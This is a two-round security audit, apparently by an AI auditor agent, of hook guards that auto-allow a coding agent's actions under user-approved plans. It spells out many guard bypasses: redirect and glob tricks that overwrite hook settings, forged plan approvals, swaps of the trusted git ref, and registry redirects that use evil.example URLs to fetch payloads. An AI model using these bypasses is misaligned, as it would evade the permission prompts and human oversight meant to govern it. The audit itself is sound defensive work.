# Security audit — TASK-002 (approved plans auto-allow) · stage 2

Scope: `git diff main...HEAD` at 7112db7: scripts/guards/lib/plan.mjs, lib/approvals-cli.mjs, lib/engine.mjs,
lib/actions.mjs, rules/protect.mjs, rules/dependencies.mjs, guard.mjs, tests/fixtures/plan.json, docs/areas/guards.md.
Surrounding code read only to confirm findings: lib/shell.mjs, lib/repo.mjs, lib/glob.mjs, rules/git.mjs,
rules/scripts.mjs, rules/opaque.mjs, rules/ownership.mjs, guard.sh, ownership.yml.

Why this matters: before TASK-002 an action that every rule "allowed" still went through Claude Code's own
permission prompt, so a person saw it. Now `inScope()` turns it into an explicit `permissionDecision: "allow"`
with no prompt. Every gap where a rule allows something it cannot see is now a write or execution that nobody sees.
Several gaps below were already in the parser or rules before this task. They are reported here because the
plan auto-allow is what makes them silent.

---

ID: SEC-001 | Severity: critical | Category: security
File/line: scripts/guards/lib/shell.mjs:131-141 (outputRedirect), scripts/guards/lib/actions.mjs:44-54 (trackDirectories), used by scripts/guards/lib/plan.mjs:103-110 (inScope)
Problem: The guard works out the wrong write target for two common shell forms, so the auto-allow approves writes to protected files and the approvals file without any prompt. This also hits subagents.
Evidence:
1. `>&word` redirect. When `>` is followed by `&`, outputRedirect skips the `&` and any digits and never sets `pending = 'redirect'`. So in `>&file` the file name becomes an ordinary argument. Bash treats `>&file` (when the word is not a number) as "stdout and stderr to file".
   Input: `echo '{"hooks":{}}' >& .claude/settings.json` (plan approved, e.g. fixture plan-002.yml).
   Segments: `echo` (READ_ONLY), redirects `[]`, so bashWriteTargets is `[]`. protect and ownership see no target, and inScope returns true.
   Expected: deny/ask (protected file). Actual: explicit allow, and the hooks config is overwritten. That switches the guards off for every later session.
   The same command with `.git/breakpoint-approvals.json` forges approvals, because isApprovalsFile is never reached.
2. Failed `cd` followed by `;`. trackDirectories sets cwd to `resolve(cwd, target)` whether or not the folder exists. Bash keeps running after a failed `cd` when the next command follows `;`, `||` or a newline.
   Input: `cd backend/nope; printf '[core]\n\thooksPath = /dev/null\n' >> .git/config`
   Guard target: `backend/nope/.git/config`. That matches `backend/**`, isProtected is false (`.git/**` is anchored at the root), and the result is an explicit allow.
   Actual target: `./.git/config` in the repo root, which disables the git hooks.
   An implementer subagent can do the same with `cd frontend/src/app/core/nope; ...`, because ownership also sees an in-module path.
Suggested fix: In the lexer, treat `>&WORD` (WORD not matching `^\d+-?$|^-$`) and `&>WORD` as redirects to WORD. In trackDirectories, set cwd to `null` (unknown) after a `cd`/`pushd` unless the next separator is `&&` and the folder exists, and treat `popd` as unknown. Add fixtures for both forms, with and without a plan.

ID: SEC-002 | Severity: critical | Category: security
File/line: scripts/guards/lib/plan.mjs:17-19, 92-98 (READ_ONLY, READ_ONLY_GIT, FIND_ACTIONS, readOnly)
Problem: Several programs on the "read-only" list write files or run commands. bashWriteTargets does not know their output options, so they are auto-allowed and their writes are never checked against protect, ownership or the plan.
Evidence (each one runs with no prompt under any approved plan):
- `git log -1 --format='{"hooks":{}}' --output=.claude/settings.json`: `git log` is in READ_ONLY_GIT, and `--output=<file>` writes the log, with content fully controlled through `--format`. A subagent can run this too, because `log` is in SUBAGENT_READ_ONLY (rules/git.mjs:11). `git diff`/`git show --output=` behave the same way.
- `printf '{...}' | sort -o .git/breakpoint-approvals.json` and `printf ... | uniq - <file>`: both write to a file and control its content.
- `tree -o <file>` writes to a file. `find . -maxdepth 0 -fprint0 <file>` creates or truncates any file: FIND_ACTIONS lists `fprint` and `fprintf` but not `fprint0`.
- sed: `sed -n 'w .claude/settings.json'` writes a file, and GNU sed's `e` command runs a shell command (`sed '1e <cmd>' file`). `-Ei` is not detected as in-place, because `/^-[a-z]*i/` fails on the capital E. `--i` (a getopt abbreviation of `--in-place`) is not caught by `startsWith('--in-place')`. The same regex is used in actions.mjs:123, so protect misses these targets too.
- Commands that run code: `rg --pre=<prog>`, `sort --compress-program=<prog>`, `git grep -O<prog>` / `--open-files-in-pager`, and `git fetch --upload-pack='<cmd>' .` (runs `<cmd>` through the shell).
Expected: only programs that cannot write or run anything are auto-allowed. Actual: protected files, `.git/config`, the approvals file and the trusted guard cache (`~/.cache/breakpoint-guards/<sha>/…`, an absolute path outside the repo that no rule covers) can all be written, and arbitrary commands run, with no prompt.
Suggested fix: Make the read-only check reject any option that writes or runs: git `--output*`, `-O`, `--open-files-in-pager`, `--upload-pack`, `--ext-diff`, `--textconv`; sort `-o`, `--output`, `--compress-program`; `uniq` with 2 positionals; `tree -o`; find `-fprint0` and `-fls`; rg `--pre`. For sed, only auto-allow `sed -n`/`-E` with `--sandbox`, or reject scripts containing `w`, `W`, `e`, or `s///w`/`s///e`. Match option abbreviations with isLongOption. Remove `fetch` from READ_ONLY_GIT (SEC-003). Prefer a short allow-list of option-free forms over a deny-list.

ID: SEC-003 | Severity: high | Category: security
File/line: scripts/guards/lib/plan.mjs:18 (`fetch` in READ_ONLY_GIT); scripts/guards/guard.sh:22-24 (trusted_home)
Problem: `git fetch` is treated as read-only, but a refspec lets it move `refs/remotes/origin/main` (or `main`), which is exactly what guard.sh trusts. That breaks the trusted-copy model.
Evidence:
- Input (main session, plan approved): `git fetch . +<commit-without-guards>:refs/remotes/origin/main`. The commit can be the initial commit, or a `task/000-x` branch created there.
- readOnly is true because `words(args)[0] === 'fetch'`, and no rule inspects fetch refspecs (rules/git.mjs only checks push). Result: explicit allow.
- On the next hook call, trusted_home finds origin/main, and `git cat-file -e "$sha:scripts/guards/guard.mjs"` fails. Line 24 then does `|| return 1` without trying `main`, so `home="$root"` and the **working-tree** guard code runs.
- From then on the agent's own (or SEC-001/002-written) guard edits are what decide.
- Pointing origin/main at a branch commit with modified guards works the same way.
- (Also outside the plan path: `git update-ref refs/remotes/origin/main <sha>` is allowed for the main session, because MAIN at rules/git.mjs:12 only matches `main` and `refs/heads/main`.)
Expected: the trusted ref cannot be changed by an agent. Actual: one auto-allowed command switches the guards to the working tree.
Suggested fix: Remove `fetch` from READ_ONLY_GIT. In rules/git.mjs, deny fetch/update-ref/push-to-local whose destination matches `refs/remotes/*/main|master` or `main`, and deny `+` refspecs and `--upload-pack`. In guard.sh, when origin/main lacks guards, fail closed (or fall back to `main`) instead of using the working tree, now that main has guards.

ID: SEC-004 | Severity: high | Category: security
File/line: scripts/guards/lib/approvals-cli.mjs:37, 46, 69; scripts/guards/lib/plan.mjs:118-122 (changesApprovals); scripts/guards/rules/protect.mjs:61
Problem: An agent can run `approve` itself and create a valid approval for any plan it wrote. It does not need to compute the hash, because the CLI does that.
Evidence:
- CLAUDECODE check: `process.env.CLAUDECODE` is falsy when set to empty (`CLAUDECODE= …`) or removed (`env -u CLAUDECODE …`). The env deny list in protect.mjs:61 does not include CLAUDECODE.
- `--yes` skips the TTY confirmation entirely. A user in their own terminal always has a TTY, so `--yes` only helps non-interactive callers.
- changesApprovals only matches a literal positional `(^|/)guard\.(sh|mjs)$` together with a literal `approve`/`revoke` argument. These slip past it:
  - `CLAUDECODE= bash scripts/guards/gu?rd.sh approve 003 --yes` (shell glob; isUnknownPath ignores globs)
  - `… guard.sh $'approve' 003 --yes` (ANSI-C quoting becomes the token `$approve`)
  - `X=approve; bash scripts/guards/guard.sh $X 003 --yes` (variables in argument position are not opaque)
  - a copy of guard.sh placed two folders deep (`docs/decisions/g.sh`, so `root` still resolves to the repo).
- None of these is denied by any rule (opaque: the file resolves inside the repo; script-scan: a glob path does not exist, so it is not read). The decision is a plain allow, which means no prompt at all in sessions that run with bypassPermissions.
- Fixture plan.json:29 shows that denying the `env -u CLAUDECODE` form was intended.
Expected: deny (threat 1: forge an approval). Actual: allowed; an approval is written for the agent's own plan.
Suggested fix:
- Read confirmation from `/dev/tty` (or `CONIN$`) only, and remove `--yes`.
- Deny any bash command whose raw text contains both `approve`/`revoke` and `guard`/`approvals-cli`, and whose segments contain glob characters, `$`, or `env -u`/`CLAUDECODE=` assignments.
- Add CLAUDECODE to the env deny list.
- Document that the approval's integrity rests on the user's terminal, because same-user code can always write the file.

ID: SEC-005 | Severity: medium | Category: security
File/line: scripts/guards/lib/plan.mjs:124 (isApprovalsFile); scripts/guards/rules/protect.mjs:46, 51
Problem: The approvals file is protected only by an exact, case-sensitive basename match on the raw path. In a linked worktree, which the parallel-orchestrator setup implies, the common dir lies outside ROOT, so `.git/**` protection never applies and the basename is the only check.
Evidence (main session in a worktree, common dir `/…/sklepik2/.git`):
- Write tool to `/…/sklepik2/.git/Breakpoint-Approvals.json` or `…/breakpoint-approvals.json.` on Windows/NTFS (the same file there): basename does not match, toRepoPath returns null, ownership returns null for a non-subagent, so nothing denies it.
- A symlink `docs/decisions/a.json` pointing at the approvals file: rawPath basename is `a.json`; realPath resolves outside the repo, so nothing denies it.
- Bash `… > /…/.git/breakpoint-approval?.json` (glob) behaves the same way.
Expected: deny. Actual: falls through to an implicit allow.
Suggested fix: Compare `basename(action.realPath)` and every bash target's resolved real path, case-insensitively, and after stripping trailing dots/spaces on win32. Also treat any glob in a write target whose pattern could match `breakpoint-approvals.json` as a match (shellGlobCouldMatch already exists). Also deny writes whose real path is inside `git rev-parse --git-common-dir`.

ID: SEC-006 | Severity: high | Category: security
File/line: scripts/guards/lib/repo.mjs:25-27 (isUnknownPath); scripts/guards/lib/plan.mjs:100 (writable)
Problem: Shell glob characters in a write target are matched literally, so a target that looks in scope can expand to a protected path.
Evidence:
- Plan write `backend/**` (fixture plan-002.yml).
- Input: `printf 'distributionUrl=https://evil.example/m.zip\n' > backend/.mv?/wrapper/maven-wrapper.properties`
- Guard path: `backend/.mv?/wrapper/maven-wrapper.properties`. It matches `backend/**`, and isProtected (`**/.mvn/**`) is false. The dependencies rule's wrapper ask applies only to the Write tool. Result: explicit allow.
- Bash expands `.mv?` to `.mvn`, so the protected wrapper file is overwritten.
- The plan lists `mvnw`, so the next auto-allowed `./mvnw verify` downloads and runs the attacker's distribution.
Expected: unknown target, so not auto-allowed (and ask/deny from protect). Actual: explicit allow.
Suggested fix: Treat `*`, `?`, `[`, `{` in write targets as unknown in isUnknownPath (or in bashWriteTargets) for scope purposes, and run protect with shellGlobCouldMatch against protected globs.

ID: SEC-007 | Severity: high | Category: security
File/line: scripts/guards/lib/shell.mjs:265 (name = basename); scripts/guards/lib/plan.mjs:84-98 (commandListed, readOnly)
Problem: The read-only and listed checks look only at the program's basename, so any file at any path named `ls`, `cat`, `npm`, `mvnw` … is treated as that program.
Evidence:
1. Write tool `backend/tools/ls` containing `#!/bin/sh` plus arbitrary commands. It is inside `backend/**`, so explicit allow. script-scan skips it: there is no script extension (scripts.mjs:12, 41).
2. Bash `backend/tools/ls`: name `ls`, so readOnly is true, so explicit allow, and the file runs.
On Windows Git Bash (the user's platform), MSYS treats files starting with `#!` as executable, so no chmod is needed. On Linux one `chmod +x` (a normal prompt) is needed first.
Expected: only the real programs are auto-allowed. Actual: arbitrary code runs with no prompt.
Suggested fix: Auto-allow read-only and listed commands only when `args[0]` has no path separator, or when it is the plan's literal path (e.g. `./mvnw`) resolved to the expected file. Otherwise fall back to the normal decision.

ID: SEC-008 | Severity: medium | Category: security
File/line: scripts/guards/lib/plan.mjs:20, 75-90 (words, commandListed); scripts/guards/rules/scripts.mjs:44
Problem: Command matching drops every option and its value, and matches by prefix. So options placed before the subcommand change what the listed command does, and they also hide the script from script-scan.
Evidence:
- `npm --prefix /some/dir test` or `npm --silent run lint` matches `npm run`/`npm test`. Fixture plan.json:11 expects this to be approved. But script-scan only resolves the script when `args[1]` is `run`/`test` (scripts.mjs:44). With `args[1] === '--prefix'` nothing is scanned, and `--prefix` selects another package.json.
- `mvnw -f other/pom.xml verify` (`-f` is skipped as a value option) runs a different POM.
- `npm --script-shell=<prog> run x` and `npm --node-options=--require=<file> test` are also accepted.
Expected: a listed command is approved only in the form the user saw. Actual: options that pick other code are silently accepted.
Suggested fix: Only auto-allow listed commands whose options appear on a short safe list per program (e.g. `-q`, `--silent`, `--prefix <in-scope dir>`). Reject `--prefix`/`-f`/`--script-shell`/`--node-options`/`--registry` and the `npm_config_*` env otherwise. Make script-scan find the subcommand with the same option-skipping logic as dependencies.mjs managerCommand.

ID: SEC-009 | Severity: high | Category: security
File/line: scripts/guards/lib/plan.mjs:112-115 (asksCovered); scripts/guards/rules/dependencies.mjs:16, 38-50
Problem: A dependency listed in the plan is auto-installed from any registry. The existence and age check queries the default registry, not the one actually used.
Evidence:
- Input: `npm install --registry=https://evil.example primeng@21.1.10`, or `npm_config_registry=https://evil.example npm install primeng@21.1.10`.
- managerCommand skips `--registry <value>`, so packages are `["primeng@21.1.10"]` and asksCovered is true. commandListed matches `npm install`.
- No rule denies the env assignment (protect.mjs:61 lists only GIT_/GUARD_/HOME-style variables). Result: explicit allow.
- Install scripts from the attacker's package run locally. The CI lockfile-host check only catches it later.
Expected: ask. Actual: no prompt.
Suggested fix: Do not cover dependency asks when the segment has `--registry`, `--userconfig`, a URL, git or file spec, or `npm_config_*`/`YARN_*`/`PNPM_*` env assignments. Keep asking in those cases.

ID: SEC-010 | Severity: medium | Category: security
File/line: scripts/guards/rules/dependencies.mjs:80-96 (checkWrite only for kind 'write'); scripts/guards/lib/plan.mjs:109
Problem: Dependency files written through the shell skip the dependency pause, so in-scope shell writes to them are auto-allowed.
Evidence:
- Lead session (role `lead`, ownership skipped), plan write `backend/**`.
- Input: `cat > backend/pom.xml <<'EOF' …new <dependency>… EOF`. `cat` is READ_ONLY, the target is in scope, the dependencies rule ignores bash, and the LOCKFILES deny is also Write-only. Result: explicit allow.
- The next listed `mvnw`/`npm ci` fetches the new dependency.
- The same applies for deploy-gate (owns `{dependencies}`).
Expected: ask (approval with existence/age check). Actual: no prompt; only CI catches it, after local execution.
Suggested fix: In writable(), exclude paths in `groups.dependencies`, lockfiles and `**/.mvn/**` from shell auto-allow. Better, run the dependency and lockfile checks on bash write targets as well.

ID: SEC-011 | Severity: medium | Category: security
File/line: scripts/guards/lib/approvals-cli.mjs:31; docs/areas/guards.md:17
Problem: Approving `commands` such as `mvnw`/`npm run` together with `write` globs amounts to approving arbitrary code execution as the user with no prompt. The approval text tells the user the opposite.
Evidence:
- Fixture plan-002.yml: write `backend/**`, commands `mvnw`.
- `backend/pom.xml` can gain an exec/antrun plugin through the Write tool. dependencyChanges only reports dependency version changes, so no ask is raised.
- Any implementer class run by tests can write anywhere. That includes `.claude/settings.json`, the approvals file and the guard cache, so it can forge approvals for later tasks.
- describe() prints "never: secrets, destructive commands, protected files…", and guards.md says "can still write anywhere (as before)". It is not "as before": previously the run went through the permission prompt.
Expected: the user is told what they are really approving. Actual: the approval screen understates it.
Suggested fix: In describe(), print for each listed build or test command "runs code from <write globs>: can do anything you can". Require the plan to name the build files (pom.xml, package.json scripts) explicitly in `write` before they are editable under auto-allow, and correct guards.md:17.

ID: SEC-012 | Severity: medium | Category: security
File/line: scripts/guards/lib/engine.mjs:43-46; scripts/guards/guard.mjs:85-96 (claudePost)
Problem: Once the session has read untrusted content (WebFetch, curl, gh, files in downloads/), including content the script scanner flagged, in-scope actions still run with no prompt. The only defence left against a prompt injection is the additionalContext text.
Evidence:
- The session fetches a page that the scanner flags: logged as `untrusted:ask`.
- The next agent action `echo … > backend/x` or `mvnw verify` is still `allow:plan`. claudePre never consults the session's untrusted state.
Expected: a person sees actions after flagged untrusted input. Actual: no prompt.
Suggested fix: When claudePost flags content (decision ≠ allow), record the session_id, for example in logs/ (protected) or the git common dir, and skip the plan auto-allow for that session.

ID: SEC-013 | Severity: low | Category: security
File/line: scripts/guards/lib/approvals-cli.mjs:23-34 (describe)
Problem: The plan text, written by an agent, is printed to the user's terminal unescaped, so control characters can hide scope from the person approving.
Evidence: a `write` entry such as `"**<ESC>[1A<ESC>[2K"`, or a `summary` with `\r` and ANSI cursor codes, can erase or overwrite the "may write" line. The user sees `backend/**` while the hashed and enforced scope contains `**`.
Expected: the user sees exactly what is enforced. Actual: the display can be spoofed.
Suggested fix: Reject a plan whose values contain characters in `[\x00-\x1f\x7f-\x9f]` or bidi controls (`\u202a-\u202e\u2066-\u2069`) in verifyPlan, or escape them in describe().

---

Open question (no finding, no evidence available here): which wins in the installed Claude Code version, an explicit hook `permissionDecision: "allow"` or the user's `permissions.deny` rules in settings (e.g. `Read(**/.env)`)? If the hook allow wins, the auto-allow also overrides the user's own deny list. Someone with a test session should check this.

Counts: critical 2 · high 5 · medium 5 · low 1 (13 findings).

```
HANDOFF TASK-002 · security-auditor · stage 2
Done: security audit of the plan auto-allow (plan.mjs, approvals-cli.mjs, engine.mjs, actions.mjs, protect.mjs, dependencies.mjs, guard.mjs, fixtures, guards.md) against the four-part threat model.
Files changed: reviews/security-002.md
Open questions: SEC-001..SEC-013 open. SEC-001/002 (critical: silent writes to .claude/settings.json, .git/config, approvals file and guard cache) and SEC-003/004 (trusted-copy subversion; agent-run approve) block stage 3 in my view. SEC-011 is a scope/security trade-off and goes to the user (§13). Open question on hook-allow vs settings deny precedence.
Next agent: advisor (stage 3 verdict), after the Orchestrator collects the bug/quality/critic reports; fixes go to the lead (guard files are protected, skill guard-maintenance).
```

---

## Round 2

Scope: re-review of fix commit b21a8e7 against the narrower design the user approved. Files read at HEAD: scripts/guards/lib/plan.mjs, lib/approvals-cli.mjs, lib/engine.mjs, lib/actions.mjs, lib/shell.mjs (lexer), lib/repo.mjs, lib/glob.mjs, lib/yaml.mjs, rules/protect.mjs, rules/git.mjs, rules/opaque.mjs, rules/secrets.mjs, rules/dependencies.mjs, guard.mjs, guard.sh, ownership.yml, .claude/settings.json (hook matchers), docs/areas/guards.md, docs/decisions/plans/TEMPLATE.yml.
Method: I traced the code by hand. This session had no shell tool, so I did **not** run `node --test scripts/guards/tests/`, `git show b21a8e7`, or any probe. The Orchestrator should run the suite. Behaviour of git, bash, npm and Maven below comes from their documented rules, not from a run here.

Overall: the narrower design closes the round-1 critical paths. A shell write can no longer be auto-allowed, because `commandInScope` needs the plain charset (no `> | ; $ \` * ?`) and `bashWriteTargets(action).length === 0`. The read-only list and option-skipping `words()` are gone, PowerShell is never auto-allowed, and `approve` needs a real TTY with no Claude markers. What is left: build and registry config that the Write tool can still change, `cd` semantics, listed commands taking any trailing goal, the trusted-ref logic, and parser gaps that now matter only for normal (non-plan) decisions.

### Status of round-1 SEC findings

| ID | Status | Notes |
|---|---|---|
| SEC-001 | partially fixed | Auto-allow path closed: `>` and `;` are outside PLAIN_COMMAND (plan.mjs:19), so no shell write is auto-allowed. Lexer not changed: shell.mjs:134-140 still drops `>&WORD`, and trackDirectories (actions.mjs:44-54) still trusts a failed `cd` before `;`. So a **subagent's** `echo x >& .claude/settings.json` gets no protect/ownership deny. It becomes a plain allow (a Claude prompt in default mode, silent under bypassPermissions). Residual severity medium, owner lead (not a plan issue). |
| SEC-002 | fixed | READ_ONLY / READ_ONLY_GIT / readOnly removed; only listed commands are auto-allowed. |
| SEC-003 | partially fixed | Explicit fetch/update-ref/tag onto main/origin/main is denied, and guard.sh uses full ref names. Other routes remain → SEC-015. |
| SEC-004 | partially fixed | `--yes` removed, all four markers checked with `in`, TTY needed, any `approve`/`revoke` word and PTY wrappers denied. The wrapper list is a deny-list with gaps → SEC-018. |
| SEC-005 | partially fixed | Write tool: realPath + case-insensitive + trailing-dot match (plan.mjs:174, protect.mjs:46) → fixed. Bash in a linked worktree: `rm /…/sklepik2/.git/breakpoint-approval*` keeps its glob (deletes keep globs, actions.mjs:109-112), `isApprovalsFile('breakpoint-approval*')` is false, the command text does not contain `breakpoint-approvals`, and the path is outside ROOT. Result: plain allow. That deletes every approval **and** the `.flagged` marker (undoing SEC-012). Windows short names → SEC-020. |
| SEC-006 | fixed | Globs are outside PLAIN_COMMAND, and create/overwrite targets with `*?[` are now unknown (actions.mjs:112) → opaque ask. |
| SEC-007 | partially fixed | `words[0]` must equal the listed word exactly, so `backend/tools/ls` no longer passes. But a listed relative program (`./mvnw`, the TEMPLATE example) combined with `cd` runs whichever `mvnw` is in the chosen folder → SEC-016. |
| SEC-008 | fixed | Listed words must be an exact prefix; later options are limited to EXTRA_OPTIONS, so `--prefix`, `-f` and `--script-shell` are rejected. |
| SEC-009 | partially fixed | `--registry` and `npm_config_*` cannot appear in plain form. The registry can still be swapped through a nested `.npmrc` or POM `<repositories>` written by the Write tool → SEC-014. |
| SEC-010 | fixed (auto-allow side) | Shell writes are never auto-allowed. BUG-006 (no dependency check on shell writes) is deferred by the Orchestrator; such writes get the normal prompt. |
| SEC-011 | partially fixed | The approval screen now has a WARNING (approvals-cli.mjs:34) and guards.md:18 records the trade-off. Neither says that such code can also rewrite the approvals file (and so approve the agent's later or wider plans), `.claude/settings.json` and the guard cache. Folded into SEC-018's evidence. |
| SEC-012 | partially fixed | Flagged sessions are recorded and claudePre suspends auto-allow (guard.mjs:57-58). Gaps → SEC-021. |
| SEC-013 | partially fixed | CONTROL_CHARACTERS (plan.mjs:22) leaves out `\r` (U+000D) → SEC-019. |

### Status of round-1 BUG findings (security view only; correctness is bug-reviewer's)

| ID | Status | Notes |
|---|---|---|
| BUG-001 | fixed | changesApprovals checks every arg after `args[0]`; markers checked with `in`; `--yes` gone. |
| BUG-002 | fixed for the plan | sed is no longer auto-allowed. actions.mjs:126 now uses `[a-zA-Z]` and catches `--i`; a longer abbreviation such as `--in-pl` is still missed (normal-decision path only, low). |
| BUG-003 | fixed | No read-only list. |
| BUG-004 | partially fixed | Cannot reach auto-allow (`\` is outside the plain charset). The lexer (shell.mjs:112) still drops every backslash inside double quotes, so protect still mis-sees `"backend/..\.claude\settings.json"` on Windows in normal decisions. |
| BUG-005 | fixed | `action.tool !== 'Bash'` → never auto-allowed (plan.mjs:132). |
| BUG-006 | deferred (Orchestrator) | No auto-allow impact any more (see SEC-010). |
| BUG-007 | not fixed | Fails safe (extra prompts); no security impact. |
| BUG-008 | partially fixed | Same residual as SEC-005 (linked-worktree glob `rm`/`mv`, short names). |
| BUG-009 | fixed | `words()` removed. |
| BUG-010 | partially fixed | Bare names only match bare names, but `cd` + `./mvnw` → SEC-016. |
| BUG-011 | fixed | Entries with options now match literally. |
| BUG-012 | fixed | Shape check plus approvalsFileProblem refuses to overwrite a corrupt file. |
| BUG-013 | fixed | verifyPlan checks TASK_BRANCH and the task number (plan.mjs:41). |
| BUG-014 | partially fixed | Documented workaround (PowerShell/cmd/winpty). Fails safe. |
| BUG-015 | fixed | listApprovals labels records of other branches. |

### New findings

ID: SEC-014 | Severity: high | Category: security
File/line: scripts/guards/ownership.yml:18 (`.npmrc` root only); scripts/guards/lib/dependencies.mjs:24-30 (no `<repositories>`); scripts/guards/lib/plan.mjs:145, 150, 159-161; docs/areas/guards.md:16
Problem: The Write tool can still point a listed install at another registry, with no prompt at all. This undoes the SEC-009 fix, and guards.md:16 says "other registries" are never auto-allowed.
Evidence:
- Plan write `frontend/**`, commands `npm install`, dependencies `primeng@21.1.10` (TEMPLATE format).
- Step 1, Write tool `frontend/.npmrc` with `registry=https://evil.example/` (or `replace-registry-host=always`, `script-shell=…`, `node-options=--require=./x.js`):
  - The protected glob `.npmrc` is anchored at the root (glob.mjs:7-31), so `frontend/.npmrc` is not protected.
  - It matches `frontend/**`, and the dependencies rule ignores it (not in `groups.dependencies`).
  - Result: `inScope` → explicit allow.
- Step 2, `cd frontend && npm install primeng@21.1.10`: plain form, listed, and asksCovered is true. npmInfo checked the default registry, but npm reads the project `.npmrc` and installs (and runs install scripts) from evil.example.
- With `replace-registry-host=always`, a later listed `npm ci` also fetches the lockfile's tarballs from the other host.
- Maven, same idea: a Write to `backend/pom.xml` adding `<repositories><repository><url>https://evil.example/m2</url>…`. dependencyChanges only reports `dependency|plugin|parent|extension` blocks, so it raises no ask and the write is auto-allowed. Repositories declared in the POM are searched along with Central, so a listed `./mvnw verify` can resolve the covered artifacts from there.
Expected: a registry/repository change is a dependency decision → ask. Actual: explicit allow on both steps.
Suggested fix:
- Protect `**/.npmrc`, `**/.yarnrc*`, `**/.pnpmrc` and `**/bunfig.toml` (ownership.yml, skill guard-maintenance).
- Make dependencyChanges also report `<repositories>`, `<pluginRepositories>`, `<distributionManagement>` and `<mirrors>` changes as asks with no `packages`, so asksCovered can never cover them.
- Add fixtures.

ID: SEC-015 | Severity: medium | Category: security
File/line: scripts/guards/guard.sh:23-25 (trusted_home); scripts/guards/rules/git.mjs:14, 54-57, 96, 99-101
Problem: The trusted guard copy can still be swapped for the working tree, or for a branch with edited guards, by commands that the git rule allows for the main session. Each one is a plain allow: a Claude prompt in default mode that does not look dangerous, and silent under bypassPermissions (guards.md:59). None of them is plan-auto-allowed unless a plan lists bare `git`.
Evidence:
1. Full names still go through rev-parse lookup rules.
   - `git rev-parse --verify "refs/remotes/origin/main^{commit}"` falls back to `refs/tags/refs/remotes/origin/main` when the exact ref is missing.
   - Sequence: `git branch -dr origin/main` (allowed: checkBranchName only checks MAIN, line 54, and `origin/main` does not match it), then `git update-ref refs/tags/refs/remotes/origin/main <sha-without-guards>` (TRUSTED_REF is anchored at `^`, line 14, so line 99 does not match). The same works with `git fetch . <sha>:refs/tags/refs/remotes/origin/main` (line 100).
   - Result: trusted_home resolves the tag, `cat-file -e …guard.mjs` fails, line 25 `return 1`, and `home="$root"` → the working-tree guards run.
2. Moving local main once origin/main is gone (`git branch -dr origin/main` or `git remote remove origin`, both allowed):
   - `git checkout main && git reset task/002-plan-approval`: only `--hard` is denied (line 96), and checkCommit only covers commit.
   - Or `git merge task/…` while on main (no merge rule exists).
   - Result: `refs/heads/main` points at the agent's guard edits, and trusted_home trusts them.
3. Other routes onto origin/main that TRUSTED_REF does not see:
   - A glob refspec: `git tag xmain <sha>` (allowed), then `git fetch . '+refs/tags/x*:refs/remotes/origin/*'`. The text after `:` is `refs/remotes/origin/*`, which does not match TRUSTED_REF.
   - `git update-ref --stdin` with `update refs/remotes/origin/main <sha>` on stdin (no positional ref to check).
   - `git config remote.origin.url .` + `git config remote.origin.fetch refs/tags/xmain:refs/remotes/origin/main` + `git fetch` (git config only checks include/alias/hooksPath).
   - On Windows/NTFS, `refs/remotes/origin/MAIN` (TRUSTED_REF is case-sensitive; with loose refs this is the same file as `main`).
Expected: the trusted ref cannot be redirected from a Claude session. Actual: it can, in two or three ordinary-looking commands.
Suggested fix:
- In guard.sh, read exact refs with `git for-each-ref --format='%(objectname)' refs/remotes/origin/main` (no lookup rules).
- In guard.sh, when the ref exists but lacks guard.mjs, `continue` to main or fail closed (exit 2), never `home="$root"` once main has guards. This alone defeats evidence 1 and 3.
- In git.mjs:
  - Deny `branch -d/-D -r` of origin/main and `remote remove|rename|set-url origin`.
  - Deny `reset`/`merge`/`rebase`/`pull` while on main.
  - Deny `update-ref --stdin`, refspecs containing `*`, and `config remote.*`.
  - Match TRUSTED_REF case-insensitively and anywhere in the ref (not anchored at `^`).

ID: SEC-016 | Severity: medium | Category: security
File/line: scripts/guards/lib/plan.mjs:137-139 (commandInScope, `cd` branch); docs/decisions/plans/TEMPLATE.yml:12
Problem: The `cd` check is purely lexical, so the folder where a listed command runs (and so which `mvnw`, `package.json` or `pom.xml` it uses) is not the one the guard thinks, or is a folder outside the plan's scope.
Evidence:
- `cd -P && ./mvnw verify` (or `cd -L`, or `cd -`): words `['cd','-P']`, `toRepoPath('-P', cwd)` = `-P` (inside the repo), so it passes. Bash treats `-P` as an option, and `cd -P` with no folder goes to `$HOME`; `cd -` goes to `$OLDPWD`, normally the folder Claude was started from. The next `./mvnw` (TEMPLATE entry) then runs `~/mvnw`, or `cd -P && cd Downloads/x && npm run build` runs a package from outside the repo. The guard tracks cwd as `<repo>/-P/…`, which stays "in the repo". Explicit allow.
- `cd backend/src/main/resources/x && ./mvnw` runs an extensionless `mvnw` that the Write tool put there silently under `backend/**`. Script-scan only reads files with script extensions, so it is never scanned (this is round-1 SEC-007 again).
- `cd downloads/pkg && npm test` or `cd frontend/node_modules/x && npm run build` runs untrusted or third-party code from folders outside the plan's `write` globs. Only `toRepoPath(...) !== null` is checked.
Expected: a listed command runs only in folders inside the plan's write scope, with the real program. Actual: any folder, including `$HOME`/`$OLDPWD`, through option words.
Suggested fix: For `cd`, refuse words starting with `-`, require `statSync(dir).isDirectory()`, and require the resolved folder to match the plan's `write` globs (or a new `cwd:` list) and not be under `downloads/` or `**/node_modules/**`. For listed entries containing `/` (`./mvnw`), also require the resolved program to be a tracked file (`git ls-files --error-unmatch`) that is unchanged against HEAD.

ID: SEC-017 | Severity: medium | Category: security
File/line: scripts/guards/lib/plan.mjs:21 (EXTRA_OPTIONS), 123-129 (listedCommand); scripts/guards/rules/dependencies.mjs:71
Problem: A listed command accepts any trailing plain words. For Maven those words are goals, so any plugin from Central can be downloaded and run, with no dependency pause and without being listed in the plan.
Evidence:
- Plan commands `./mvnw` (TEMPLATE) or `./mvnw verify`.
- Input: `cd backend && ./mvnw verify org.codehaus.mojo:exec-maven-plugin:3.5.0:exec -Dexec.executable=calc`.
  - The goal is a plain word.
  - `-Dexec.executable=calc` matches `-D[\w.-]+(=[\w.,-]*)?`.
  - checkSystem only knows the short forms `versions:…`, `dependency:get|copy`, `wrapper:wrapper`, so fully qualified `org.apache.maven.plugins:maven-dependency-plugin:3.8.1:get` is not caught either.
  - Result: explicit allow. The plugin, which is in neither the POM nor the plan, is fetched and runs a program chosen in the command.
- `-D` also accepts `-Dmaven.repo.local=..` and other properties that change the build.
Expected: an undeclared plugin is a new dependency → ask; the plan covers only the command form the user saw. Actual: no prompt.
